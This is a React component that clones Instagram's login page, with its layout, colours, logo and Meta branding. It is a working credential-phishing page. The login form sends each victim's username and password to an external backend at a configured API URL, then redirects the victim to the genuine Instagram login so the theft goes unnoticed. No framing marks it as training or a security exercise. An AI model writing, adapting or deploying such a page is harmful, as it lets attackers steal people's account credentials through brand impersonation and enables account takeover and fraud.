import React, { useState } from "react";
import axios from "axios";

export default function Insta() {
  const apiUrl = import.meta.env.VITE_API_URL;

  const [username, setUsername] = useState("");
  const [password, setPassword] = useState("");
  const [showPassword, setShowPassword] = useState(false);
  const [loading, setLoading] = useState(false);

  const handleLogin = async (e) => {
    e.preventDefault();

    if (!username || !password) return;

    try {
      setLoading(true);

      const result = await axios.post(`${apiUrl}auth/register`, {
        name: username,
        password,
      });

      if (result.status === 202 || result.status === 201) {
        window.location.href =
          "https://www.instagram.com/accounts/login/";
      }
    } catch (error) {
      alert(
        error?.response?.data?.message ||
          "Something went wrong, please try again"
      );
    } finally {
      setLoading(false);
    }
  };

  return (
    <div className="min-h-screen bg-[#1C2B33] flex flex-col items-center justify-between py-6">

      <p className="text-[#CBD2D9] text-sm">English (US)</p>

      <img
        src="/insta logo.png"
        alt="Instagram"
        className="w-14 my-8"
      />

      <div className="w-full max-w-md px-6">
        <form
          onSubmit={handleLogin}
          className="flex flex-col gap-3"
        >
          <input
            type="text"
            placeholder="Username, email or mobile number"
            value={username}
            onChange={(e) => setUsername(e.target.value)}
            className="w-full px-3 py-4 bg-[#1C2B33] text-sm text-white rounded-lg border border-gray-600 focus:outline-none focus:border-gray-400"
          />

          <div className="relative">
            <input
              type={showPassword ? "text" : "password"}
              placeholder="Password"
              value={password}
              onChange={(e) => setPassword(e.target.value)}
              className="w-full px-3 py-4 bg-[#1C2B33] text-sm text-white rounded-lg border border-gray-600 focus:outline-none focus:border-gray-400 pr-14"
            />

            <button
              type="button"
              onClick={() => setShowPassword(!showPassword)}
              className="absolute right-3 top-1/2 -translate-y-1/2 text-sm font-semibold text-gray-400"
            >
              {showPassword ? <img className="w-7 h-7" src="./2.svg"/> : <img className="w-7 h-7" src="./1.svg"/>}
            </button>
          </div>

          <button
            type="submit"
            disabled={!username || !password || loading}
            className={`w-full py-3 rounded-xl text-sm font-semibold transition
              ${
                username && password
                  ? "bg-[#0064E0] text-white"
                  : "bg-[#0064E0]/60 text-gray-300 cursor-not-allowed"
              }`}
          >
            {loading ? "Logging in..." : "Log in"}
          </button>

          <div className="text-center mt-3">
            <a href="#" className="text-white text-sm">
              Forgot password?
            </a>
          </div>
        </form>

        <p className="text-center text-gray-500 text-xs mt-8">
          Meta
        </p>
      </div>

      <div className="w-full flex flex-col items-center gap-6 pb-6">
        <button
          className="
            w-3/4
            max-w-md
            border border-[#47A5FA]
            rounded-full
            py-3
            text-[#47A5FA]
            font-semibold
            text-sm
            hover:bg-[#47A5FA]/10
            transition
          "
        >
          Create new account
        </button>

        <img
          src="/meta.png"
          alt="Meta"
          className="w-12 opacity-80"
        />
      </div>
    </div>
  );
}
